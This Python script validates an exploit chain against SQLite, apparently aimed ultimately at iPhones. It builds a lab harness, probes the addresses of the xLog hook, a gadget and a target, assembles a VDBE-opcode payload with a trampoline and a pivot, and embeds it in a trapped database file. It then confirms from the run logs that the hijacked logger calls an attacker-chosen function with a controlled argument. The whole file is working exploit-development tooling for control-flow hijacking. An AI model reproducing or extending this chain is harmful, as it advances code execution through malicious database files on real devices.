#!/usr/bin/env python3
"""lab_test.py - lab validation of the *vanilla* payload built by gen_stage2.py.

The Apple-numbered payload cannot run in the lab: the lab SQLite 3.54.0
amalgamation (agents/fts5-filter, agents/xzone-exploit, ...) uses the vanilla
numbering.  This script closes the loop on the vanilla side:

  1. builds the xlog-lab harness (agents/xlog-lab/build.sh) into $WORK
     (default /tmp/gen-apple-nums);
  2. probes the real addresses of the lab binary (&sqlite3Config.xLog,
     simulated gadget = agents/xlog-lab/sim_xlog.c nb_xlog_gadget, lab target);
  3. builds the xlog_gadget payload with gen_stage2.py's assembler in the
     dynamic mount layout (--trampoline 8: 8 Goto(8) + 1 pivot + 10 SetCookie
     + Halt p1=11 = 20 slots <= 21);
  4. wraps it in the trapped DB (agents/arb-write/gen_pw.py + dynamic montage
     agents/xlog-lab/gen_ff.py) and runs `sim_xlog run db out`;
  5. checks the run logs: EXACTLY the NBXLOG_GADGET call, NBXLOG_TARGET big
     with the chosen 64-bit arg (= the same markers as agents/xlog-lab).

Nothing is executed on an iPhone (directive COM.md d367d03).
"""
import argparse
import os
import re
import subprocess
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REPO = os.path.abspath(os.path.join(HERE, "..", ".."))
sys.path.insert(0, HERE)

import gen_stage2  # noqa: E402
import vdbeop  # noqa: E402

XLOG_DIR = os.path.join(REPO, "agents", "xlog-lab")
ARB_DIR = os.path.join(REPO, "agents", "arb-write")

PAYLOAD_SIZE = 901
TRAMPOLINE = 8
PIVOT_P2 = 301                 # page_size 1024 mount (lab)


def build_harness(work):
    sim = os.path.join(work, "sim_xlog")
    if os.path.exists(sim):
        return sim
    os.makedirs(work, exist_ok=True)
    env = dict(os.environ, WORK=work)
    print("[build] WORK=%s sh agents/xlog-lab/build.sh" % work)
    p = subprocess.run(["sh", os.path.join(XLOG_DIR, "build.sh")], cwd=XLOG_DIR,
                       env=env, capture_output=True, text=True, timeout=600)
    open(os.path.join(HERE, "logs", "lab_build.out"), "w").write(p.stdout + p.stderr)
    if p.returncode != 0 or not os.path.exists(sim):
        print(p.stdout[-2000:], p.stderr[-2000:])
        raise SystemExit("build failed (see logs/lab_build.out)")
    print("[build] ok ->", sim)
    return sim


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--work", default=os.environ.get("WORK", "/tmp/gen-apple-nums"))
    ap.add_argument("--no-build", action="store_true")
    ap.add_argument("--arg", type=lambda x: int(x, 0), default=0x1122334455667788)
    ap.add_argument("--runs", type=int, default=2)
    a = ap.parse_args()
    work = a.work
    os.makedirs(os.path.join(HERE, "logs"), exist_ok=True)
    os.environ["WORK"] = work

    # imports that read WORK at import time (xlog-lab/common.py)
    sys.path.insert(0, ARB_DIR)
    sys.path.insert(0, XLOG_DIR)
    import common        # noqa: E402  (agents/xlog-lab/common.py)
    import gen_ff        # noqa: E402  (agents/xlog-lab/gen_ff.py)
    import gen_pw        # noqa: E402  (agents/arb-write/gen_pw.py)

    sim = os.path.join(work, "sim_xlog")
    if not os.path.exists(sim):
        if a.no_build:
            raise SystemExit("sim_xlog missing in %s (drop --no-build)" % work)
        build_harness(work)
    pa = common.probe()
    T = pa["xlog"]
    gadget = pa["gadget"]
    target = pa["target"]
    print("lab binary addresses: T(&sqlite3Config.xLog)=0x%x gadget=0x%x target=0x%x"
          % (T, gadget, target))
    assert (T >> 32) == 0 and (gadget >> 32) == 0 and (target >> 32) == 0, \
        "lab binary must be non-PIE (high32 0)"

    args = argparse.Namespace(slide=0, pivot=PIVOT_P2, T=T, a0=gen_stage2.A0_DEFAULT,
                              sgadget=gadget, st=gen_stage2.W_T, sf=gen_stage2.W_F8,
                              sfn=target, arg=a.arg, arg0=0x1ef3aaa80 + 0x40,
                              arg1=0x1122334455667788)
    plan = gen_stage2.plan_xlog_gadget(args)
    res = gen_stage2.make_plan_payload(plan, nums="vanilla", trampoline=TRAMPOLINE)
    tbl = vdbeop.load_table("vanilla")
    print("payload: plan=%s nums=%s opcodes=%d size=%d framing=%s valid=%s sha256=%s"
          % (res["key"], res["nums"], res["nslots"], res["size"], res["framing"],
             res["ok"], res["sha256"][:16]))
    if not res["ok"]:
        for p in res["problems"]:
            print("  PROBLEM:", p)
        raise SystemExit("payload validation failed")
    for d in res["slots"][:res["nslots"]]:
        print("  " + vdbeop.fmt_slot(d, tbl))
    pay = res["payload"]

    good = 0
    for k in range(a.runs):
        tag = "lab_r%02d" % k
        src = os.path.join(work, "src_%s.db" % tag)
        db = os.path.join(work, "%s.db" % tag)
        outdb = os.path.join(work, "o%s.db" % tag)
        gen_pw.build(src, pay, 42, 1016, None)
        gen_ff.build(src, db, [])
        env = dict(os.environ, NB_XLOG_TRACE="1", NB_SETCOOKIE="1", NB_FTSTAB="1",
                   NB_JOP_TRACE="1", NB_JOP_MAX="4")
        p = subprocess.run([sim, "run", db, outdb], capture_output=True, text=True,
                           env=env, timeout=180)
        open(os.path.join(HERE, "logs", "%s.err" % tag), "w").write(p.stderr)
        open(os.path.join(HERE, "logs", "%s.out" % tag), "w").write(p.stdout)
        txt = p.stdout + "\n" + p.stderr
        m = re.search(r"NBXLOG_GADGET n=\d+ p=\S+ rc=(\d+) fn=([0-9a-f]+) arg=([0-9a-f]+)", txt)
        t = re.search(r"NBXLOG_TARGET big x=0x([0-9a-f]+) hits_big=(\d+)", txt)
        s = re.search(r"NBXLOG_SUMMARY\S* gadget_hits=(\d+) fn_big=(\d+) fn_small=(\d+)", txt)
        ngad = len(re.findall(r"NBXLOG_GADGET ", txt))
        ok = bool(m and t and int(t.group(1), 16) == a.arg and int(m.group(3), 16) == a.arg
                  and int(t.group(2)) >= 1)
        if ok:
            good += 1
        # NOTE: with OP_Halt p2=2 (blueprint-root plan) the lab reports a second
        # sqlite3_log ("database disk image is malformed") after the first abort,
        # so the gadget (still installed as xLog) fires a second time.
        print("%s exit=%d gadget=%s target_big=%s gadget_calls=%d summary=%s -> %s"
              % (tag, p.returncode, m.group(0) if m else "-", t.group(0) if t else "-",
                 ngad, s.group(0) if s else "-", "PASS" if ok else "FAIL"))
    print("SUMMARY %d/%d lab runs with fn(arg) called at the first gadget hit (arg=0x%x, "
          "vanilla numbering, %d opcodes)" % (good, a.runs, a.arg, res["nslots"]))
    return 0 if good == a.runs else 1


if __name__ == "__main__":
    sys.exit(main())
